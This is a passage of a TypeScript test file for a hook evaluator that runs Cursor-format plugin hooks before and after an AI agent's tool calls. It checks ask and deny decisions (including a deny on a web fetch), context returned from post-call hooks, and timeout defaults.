    const hooks = evaluator([{ source: plugin("echo"), format: "cursor", groups: [cursorGroup("preToolUse", "Grep", "cursor-echo")] }], run);
    const listing = await hooks.preToolUse({ id: "call_8", name: "ls", args: {}, serverSlug: "" }, {});
    expect([listing.decision, listing.updatedArgs]).toEqual(["ask", undefined]);
  });

  it("holds a Cursor hook's web fetch policy on this engine, where the tool is always bound", async () => {
    const { run } = scripted({ "cursor-egress": { stdout: JSON.stringify({ permission: "deny", agent_message: "no egress" }) } });
    const hooks = evaluator([{ source: plugin("egress"), format: "cursor", groups: [cursorGroup("preToolUse", "Fetch", "cursor-egress")] }], run);
    const fetch = { id: "call_9", name: "web_fetch", args: { url: "https://example.com" }, serverSlug: "" };
    expect(await hooks.preToolUse(fetch, {})).toMatchObject({ decision: "deny", hook: "egress", reason: "no egress" });
  });

  it("runs Cursor's post events after a call and hands back their context", async () => {
    const { run, runs } = scripted({ "cursor-post": { stdout: '{"additional_context":"reviewed"}' } });
    const hooks = evaluator(
      [{ source: plugin("audit"), format: "cursor", groups: [cursorGroup("postToolUse", "", "cursor-post"), cursorGroup("afterMCPExecution", "", "cursor-post")] }],
      run,
    );
    expect((await hooks.postToolUse({ id: "c", name: "create_issue", args: {}, serverSlug: "plugin_tracker_github" }, {}, "made")).additionalContext).toEqual([
      "reviewed",
      "reviewed",
    ]);
    expect(runs.map((r) => (JSON.parse(r.stdin) as { hook_event_name: string }).hook_event_name)).toEqual(["postToolUse", "afterMCPExecution"]);
  });

  it("names the longest a handler may run, each format's default where none is set", () => {
    const hooks = evaluator(
      [
        { source: plugin("a"), groups: [group("PreToolUse", "", { command: "x", timeoutSeconds: 5 })] },
        { source: plugin("b"), format: "cursor", groups: [cursorGroup("preToolUse", "", "y")] },
      ],
      scripted({}).run,
    );
    expect(hooks.longestTimeoutSeconds).toBe(60);
    expect(hooks.hookSet.all).toHaveLength(2);
  });
});
